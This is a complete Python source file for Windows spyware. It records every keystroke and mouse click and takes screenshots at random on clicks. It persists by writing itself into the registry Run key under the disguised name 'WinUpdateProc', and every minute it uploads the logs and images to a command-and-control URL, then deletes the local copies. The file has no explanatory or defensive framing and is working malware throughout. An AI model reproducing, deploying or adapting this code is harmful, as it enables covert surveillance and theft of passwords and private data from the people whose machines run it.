#!/usr/bin/python
# -*- coding: utf-8 -*-

import os
import sys
import time
import random
import string
import requests
import threading
from pynput import keyboard, mouse
from PIL import ImageGrab # Replacement for pyautogui to reduce dependencies
from winreg import *

# --- Settings ---
C2_URL = "http://192.168.107.133:5000/upload"
INTERVAL = 60  # Exfiltration interval in seconds
# ----------------

log_buffer = ""
pics_names = []
start_time = time.time()

def addStartup():
    try:
        fp = os.path.dirname(os.path.realpath(__file__))
        file_name = sys.argv[0].split('\\')[-1]
        new_file_path = os.path.join(fp, file_name)
        keyVal = r'Software\Microsoft\Windows\CurrentVersion\Run'
        key2change = OpenKey(HKEY_CURRENT_USER, keyVal, 0, KEY_ALL_ACCESS)
        SetValueEx(key2change, 'WinUpdateProc', 0, REG_SZ, new_file_path)
    except: pass

def take_screenshot():
    try:
        name = ''.join(random.choice(string.ascii_letters) for _ in range(5)) + ".png"
        img = ImageGrab.grab()
        img.save(name)
        pics_names.append(name)
    except: pass

def send_to_c2():
    global log_buffer, pics_names
    try:
        # Send Keystrokes
        if log_buffer:
            requests.post(C2_URL, data={'log_data': log_buffer}, timeout=5)
            log_buffer = ""
        
        # Send Screenshots
        for pic in list(pics_names):
            if os.path.exists(pic):
                with open(pic, 'rb') as f:
                    requests.post(C2_URL, files={'file': f}, timeout=5)
                os.remove(pic)
                pics_names.remove(pic)
    except: pass
    
    # Schedule next exfiltration
    threading.Timer(INTERVAL, send_to_c2).start()

def on_press(key):
    global log_buffer
    timestamp = time.strftime("%H:%M:%S")
    try:
        k = str(key.char)
    except AttributeError:
        k = str(key)
    log_buffer += f"[{timestamp}] Key: {k}\n"

def on_click(x, y, button, pressed):
    if pressed:
        global log_buffer
        timestamp = time.strftime("%H:%M:%S")
        log_buffer += f"[{timestamp}] Mouse: {button} at ({x}, {y})\n"
        if random.random() > 0.8: # Randomly take screenshots on clicks
            take_screenshot()

# --- Execution ---
if __name__ == "__main__":
    addStartup()
    
    # Start the background exfiltration loop
    send_to_c2()

    # Start Mouse and Keyboard listeners
    key_listener = keyboard.Listener(on_press=on_press)
    mouse_listener = mouse.Listener(on_click=on_click)

    key_listener.start()
    mouse_listener.start()
    
    key_listener.join()
    mouse_listener.join()


